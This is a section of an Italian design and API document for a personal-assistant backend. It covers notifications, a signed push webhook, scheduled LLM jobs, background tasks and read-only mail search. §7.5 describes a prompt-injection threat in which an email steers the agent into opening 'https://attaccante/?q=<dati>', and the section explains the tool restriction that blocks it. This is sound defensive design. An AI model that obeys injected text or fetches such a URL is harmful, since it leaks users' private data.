## 7. P9 «Job e notifiche» (2026-10-06, ramo `feat/p9-jobs-notify`)

> **Historical document in Italian.** This section was written in Italian before the project went public and is kept as it was; it is not translated. Newer sections are in English. Do not edit its meaning without a new section that supersedes it.

Aggiunte retro-compatibili; nulla di esistente cambia forma. Progetto completo nelle note di progetto P9 (private) §4.4, §4.8, §11.

### 7.1 `notify()` — un solo punto d'uscita (`assist/notify.py`)
`await notify(user_id, payload, channel=None, *, category=None) -> DeliveryResult`
- `payload`: `{title, body, deep_link?, turn_id?, type?, category?}`; `body` troncato a 1.000 caratteri.
- Categorie: `briefing`, `reminder`, `alert`, `message`, `job` → `type` UnifiedPush
  `briefing`, `reminder`, `system`, `assist`, `system`.
- Canali: `push` (UnifiedPush, `push.send_push`), `whatsapp` (interfaccia
  `WhatsAppSender` con `available(user_id)` e `send_text(user_id, text)`, registrata dal
  sidecar con `set_whatsapp_sender()`; finché manca, risponde «whatsapp not available»),
  `both`. Con un canale solo, se fallisce si prova l'altro (`fallback_used`).
- Default: tutto `push`, `alert` = `both`.
- Esito `{delivered, delivered_count, requested, fallback_used, channels{…}, error}`.
  Nessun canale riuscito = `ERROR` nel log + contatore `notify.STATS["failed"]`; mai silenzio.
- Il ramo dei canali (`feat/p9-canali`), se ha uno stub `assist/notify_api.py`, lo riduce a
  `from .notify import *  # noqa` al merge.

### 7.2 Preferenze (app)
| Metodo e percorso | Corpo → risposta |
|---|---|
| `GET /v1/app/notify/prefs` | → `{user_id, categories{cat: canale}, defaults, briefing_time, briefing_enabled, available{push, whatsapp}, push_devices, channels, category_names}` |
| `PUT /v1/app/notify/prefs` | `{categories?{cat: push\|whatsapp\|both}, briefing_time?: "HH:MM", briefing_enabled?: bool}` (merge parziale) → come il GET; valori non validi → 422 |

Per utente (quello principale del token). File `NOTIFY_PREFS_STORE` (default `/data/notify_prefs.json`).
L'app non ha ancora la schermata: per ora l'API è documentata qui.

### 7.3 Push compatibile con Hermes — `POST /v1/internal/push/{rotta}`

> Nota (2026-11-08): «compatibile» vuol dire che gli script e i webhook scritti
> per Hermes funzionano senza modifiche. Hermes non serve: è un'integrazione
> facoltativa (`integrations/hermes/`), questa rotta è di `brain-assist`.
- Corpo `{"message": "…"}` (anche form-encoded), firma `X-Hub-Signature-256: sha256=<hex HMAC-SHA256 del corpo grezzo>`:
  **identici** a `/webhooks/push-<owner>` di Hermes. Facoltativi in più: `title`, `category`, `deep_link`.
- Rotte: `push-<owner>` (es. `push-alice`) → owner/`job`; `push` → owner/`job` con lo **stesso segreto** di
  `push-<owner>` (è l'URL scritto a mano in due script, che su Hermes dava 404). Altre con
  `PUSH_ROUTES` (JSON `{rotta: {user, category, channel?, title?, secret_route?}}`).
- Segreto: `PUSH_ROUTE_SECRETS_FILE` (JSON `{rotta: segreto}`) o `PUSH_ROUTE_SECRET_<ROTTA>`
  (maiuscole, `-`→`_`). Senza segreto la rotta risponde 403.
- Risposte: 200 `{"status":"delivered", delivered, delivery}` **solo se consegnato**;
  502 `{"status":"error","error":"Delivery failed", …}`; 401 `{"error":"Invalid signature"}`;
  404 rotta sconosciuta; 413 > 64 KB; 422 senza `message`; 429 > 30/min per rotta;
  `X-Request-ID`/`X-GitHub-Delivery` ripetuto → 200 `duplicate`.

### 7.4 Job — `POST /v1/internal/jobs/{nome}` · stato — `GET /v1/internal/status`
- Auth: `Authorization: Bearer <INTERNAL_TOKEN>` (o `INTERNAL_TOKEN_FILE`); non configurato → 503; i token `sbmcp_*` non valgono.
- Corpo JSON facoltativo: `dry_run` (nessun invio, testo nell'esito), `users` (lista), per `briefing` `mode` = `scheduled` (default) | `now`, per `compleanni` `tag`.
- Esito `{status: ok|undelivered|error, delivered, detail, users{…}, ms}` → HTTP 200 / 502 / 500. Un esito non `ok` uguale a quello già segnalato oggi per lo stesso job torna 200 con `already_reported: true` (il cron avvisa una volta, non a ogni giro); `detail` dice il perché in chiaro (es. «push: token del dispositivo revocato, riapri l’app…»). Il briefing non consegnato si tiene (`briefing_pending`): i giri successivi ritentano lo STESSO testo e la stessa voce dell’archivio, senza LLM.
- Ogni job: dati raccolti in codice → **una** chiamata LLM **senza strumenti** (`JOBS_MODEL`, default `eri-tastiera`) → `notify()`; LLM giù → testo di ripiego costruito dal codice.

| Job | Dati | Consegna |
|---|---|---|
| `compleanni` | mem0-api `/v1/crm/birthdays-today` (tag di notifica di default) + scheda Monica | `reminder`, deep link `brain://contacts`; zero festeggiati = nessun LLM, nessuna notifica, `ok` |
| `briefing` | mem0-api `/v1/today` (agenda di oggi in ora locale, task scaduti/in scadenza, compleanni, promemoria Monica), meteo Open-Meteo (`BRIEFING_PLACE`, es. `Paris`; vuoto = la casa configurata, `WEATHER_HOME_*`; nessuna delle due = niente meteo), sonno/recupero da `/v1/health/wearables` solo se di stanotte | `briefing`, titolo «Buongiorno — mercoledì 7 ottobre», testo breve; il testo completo va nella conversazione «ERI Agenda» e il deep link la apre (`brain://chat/<id>`, §35); canale da preferenze (default app) |
| `news-poll` / `news-digest` | FreshRSS della persona (connettore `freshrss`, API Fever) | ERI News, §96: flusso filtrato; newsletter mattina/sera nella conversazione «ERI News» + una notifica `briefing` |

Briefing `scheduled`: il cron gira ogni 15 min fra le 6 e le 11; il job manda a chi ha
superato il suo `briefing_time` (preferenza, default `BRIEFING_TIME`=08:30) e non l'ha ancora
ricevuto oggi (registrato solo se consegnato: un fallimento si ritenta al giro dopo).
Destinatari: `BRIEFING_USERS` (default: il proprietario dell'istanza) + chi lo accende dall'app − chi lo spegne.
Giorni, sezioni, calendario di lavoro del telefono e conversazione: ERI Agenda, §35.
Stato in `JOBS_STATE` (default `/data/jobs_state.json`).

### 7.5 Lavori in background (P5) — strumento `delegate_task`, `GET /v1/app/tasks-bg`
- Strumento `delegate_task(goal)` (in coda a `CANONICAL`): il turno risponde subito, il lavoro va in `BG_STORE` (sqlite, default `/data/bg_tasks.sqlite`).
- Worker nel processo, **uno per volta**, `BG_MODEL` (default `eri-high`), `BG_MAX_STEPS` 12, `BG_BUDGET_S` 600, solo strumenti di lettura (`ask_brain, task_list, calendar_list, contact_info, home_state, weather, web_search, read_url, mail_search`); uno strumento fuori lista chiesto dal modello non viene eseguito. Massimo 3 lavori aperti per utente (`bg.too_many`).
- **Niente egress web accanto ai dati privati nei run senza persona** (harness review 13/10/2026, `assist/egress.py`): nei lavori in background e negli schedule `read_url` è offerto solo se TUTTI gli altri strumenti del run sono pubblici (`web_search`, `weather`); con un qualunque lettore di dati privati (posta, Brain, calendario, contatti, casa, ogni strumento MCP) viene tolto, così un'injection in una mail non può aprire `https://attaccante/?q=<dati>`. La ripresa automatica dopo un'approvazione (§26.5) gira con i soli strumenti di lettura `egress.AUTORESUME_TOOLS` (niente `read_url`, niente MCP, niente scritture).
- Fine → `notify(category="message", type="assist", deep_link="brain://eri?task_id=<id>", turn_id=<id>)`; un fallimento si notifica come «Non riuscito: …».
- Riavvio: i lavori `running` tornano in coda una volta, poi `failed`.
- `GET /v1/app/tasks-bg?limit=` → `{tasks:[{id, goal, status: queued|running|done|failed, created, started, finished, result (280 car.), error, steps, notified, deep_link}]}`; `GET /v1/app/tasks-bg/{id}` → risultato intero (fuori utente → 404).
- `BG_TASKS_ENABLED=0` spegne (lo strumento lo dice al modello); `BG_WORKER=0` non avvia il worker (test).

### 7.6 Posta in sola lettura — strumento `mail_search`
- Registrato **solo** se `MAIL_ACCOUNTS_FILE` esiste all'avvio (JSON `[{name, host, port, login, password|password_env|password_file}]`, fuori dal repo, 600).
- IMAP `EXAMINE` + `BODY.PEEK` (niente `\Seen`), ricerca `SINCE` + `TEXT` (UTF-8 con literal), 8 messaggi per casella, solo per `MAIL_OWNERS` (default: il proprietario dell'istanza).
- Risposta automatica su `assistant@example.com`: **progettata, non implementata**.
- **Sostituito da §9** (posta via himalaya, ramo `feat/p9-mail-himalaya`): `mail_search`
  resta con lo stesso nome ma passa da himalaya; `MAIL_ACCOUNTS_FILE` non si usa più.

---

---

